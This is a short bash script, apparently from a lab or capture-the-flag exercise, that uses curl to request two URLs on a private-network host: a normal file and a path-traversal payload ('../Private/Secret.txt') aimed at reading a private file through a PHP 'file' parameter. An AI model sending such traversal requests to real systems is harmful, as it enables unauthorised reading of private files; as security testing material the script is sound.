#!/bin/bash
for u in 'http://10.1.1.200/UserManual.php?file=Notice.txt' 'http://10.1.1.200/UserManual.php?file=../Private/Secret.txt'; do
  echo "===== $u ====="
  curl --connect-timeout 4 --max-time 8 -sS -i "$u" | head -n 18
done
